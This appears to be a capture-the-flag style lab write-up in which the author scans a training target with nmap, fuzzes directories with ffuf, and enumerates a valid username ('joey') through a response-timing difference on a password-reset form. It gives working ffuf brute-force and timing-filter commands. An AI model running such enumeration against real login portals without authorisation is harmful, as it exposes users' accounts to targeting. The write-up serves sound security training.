---
title: 'Hunter'
date: '2026-12-07'
excerpt: 'Easy - Web'
prog: 'Hack Smarter Labs - December 2026'
type: 'labs'
---

<div class="writeup-header">
<div class="writeup-header-text">
<div class="writeup-org">Hack Smarter</div>
<h1 class="writeup-title">Hunter</h1>
<div class="writeup-date">December 2026 &middot; Labs</div>
</div>
</div>
<p class="lead mb-4"><b>Objective / Scope</b><br />
You are an operator for the Hack Smarter Red Team, currently conducting a black-box assessment on a client's external login portal. As part of the initial reconnaissance phase, our OSINT analysts have compiled a list of potential usernames.
<br /><br />
You need to identify which one is a valid username for the web application.
</p>


<h4 class="mb-3">Tasks</h4>
<p class="mb-2"><strong>Question 1:</strong> What is the valid username?</p>
<p class="mb-3">We start with running a Nmap scan.</p>

```console
user@debian:~/hunter$ nmap -sC -sV -A 10.1.241.243 -Pn
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-07 10:20 +08
Nmap scan report for 10.1.241.243
Host is up (0.27s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 8c:ff:95:6d:91:0a:1c:cc:76:59:57:af:68:2b:67:cd (ECDSA)
|_  256 d1:da:db:c5:55:59:55:95:bf:fb:a5:e1:8c:ea:7a:ec (ED25519)
80/tcp open  http    Werkzeug httpd 3.1.4 (Python 3.10.12)
|_http-server-header: Werkzeug/3.1.4 Python/3.10.12
|_http-title: HackSmarter Portal - Login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 53.25 seconds
```

<p class="mb-3">Port 80 is open, which indicates that a web app is running on the target. We need to discover what the possible pages that exist on the web app are.</p>

```console
ser@debian:~/hunter$ ffuf -u http://10.1.241.243/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -fc 404 -t 100

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.1.241.243/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 100
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

# Attribution-Share Alike 3.0 License. To view a copy of this [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 318ms]
# This work is licensed under the Creative Commons [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 326ms]
# Suite 300, San Francisco, California, 94105, USA. [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 327ms]
# directory-list-lowercase-2.3-medium.txt [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 319ms]
#                       [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 320ms]
#                       [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 320ms]
# Priority-ordered case-insensitive list, where entries were found [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 318ms]
# on at least 2 different hosts [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 326ms]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/ [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 326ms]
#                       [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 326ms]
                        [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 326ms]
#                       [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 321ms]
# Copyright 2007 James Fisher [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 326ms]
# or send a letter to Creative Commons, 171 Second Street, [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 327ms]
login                   [Status: 405, Size: 153, Words: 16, Lines: 6, Duration: 364ms]
reset                   [Status: 200, Size: 1927, Words: 443, Lines: 50, Duration: 288ms]
                        [Status: 200, Size: 1993, Words: 453, Lines: 49, Duration: 319ms]
:: Progress: [207643/207643] :: Job [1/1] :: 156 req/sec :: Duration: [0:22:10] :: Errors: 0 ::
```

<p class="mb-3">There are only two results returned: <code>/login</code> and <code>/reset</code>. We first attempt to login using the usernames provided.</p>

```console
user@debian:~/hunter$ ffuf -u http://10.1.241.243/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=FUZZ&password=1234' -w usernames.txt -fw 453

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : http://10.1.241.243/login
 :: Wordlist         : FUZZ: /home/user/hunter/usernames.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ&password=1234
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 453
________________________________________________

:: Progress: [301/301] :: Job [1/1] :: 60 req/sec :: Duration: [0:00:05] :: Errors: 0 ::
```

<p class="mb-3">However this attempt did not produce any results. So we move on to repeating the same approach but for the <code>/reset</code> page.</p>

```console
user@debian:~/hunter$ ffuf -u http://10.1.241.243/reset -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=FUZZ' -w usernames.txt -fw 468

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : http://10.1.241.243/reset
 :: Wordlist         : FUZZ: /home/user/hunter/usernames.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response words: 468
________________________________________________

:: Progress: [301/301] :: Job [1/1] :: 50 req/sec :: Duration: [0:00:06] :: Errors: 0 ::
```

<p class="mb-3">Our attempt is still unsuccessful. It could be that there are additional functions triggered for a valid user which may lead to delay. This means we need to shift our approach to inspecting the required duration of the request.</p>

```console
user@debian:~/hunter$ ffuf -u http://10.1.241.243/reset -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'username=FUZZ' -w usernames.txt

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : http://10.1.241.243/reset
 :: Wordlist         : FUZZ: /home/user/hunter/usernames.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

dennis                  [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 349ms]
kenneth                 [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 351ms]
timothy                 [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 353ms]
larry                   [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 353ms]
edward                  [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 377ms]
raymond                 [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 362ms]
...
[truncated]
...
```

<p class="mb-3">The usernames on average return the duration of roughly 300ms to 500ms. Now we need to filter out requests that take more than 500ms.</p>

```console
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : http://10.1.241.243/reset
 :: Wordlist         : FUZZ: /home/user/hunter/usernames.txt
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response time: <500
________________________________________________

joey                    [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 1181ms]
:: Progress: [301/301] :: Job [1/1] :: 58 req/sec :: Duration: [0:00:05] :: Errors: 0 ::
```

<p class="mb-3">We now get only one username returned that requires a duration of more than 1000ms.</p>
<p class="mb-5"><strong>Answer:</strong> joey</p>
<br />


<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hacking Lab.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>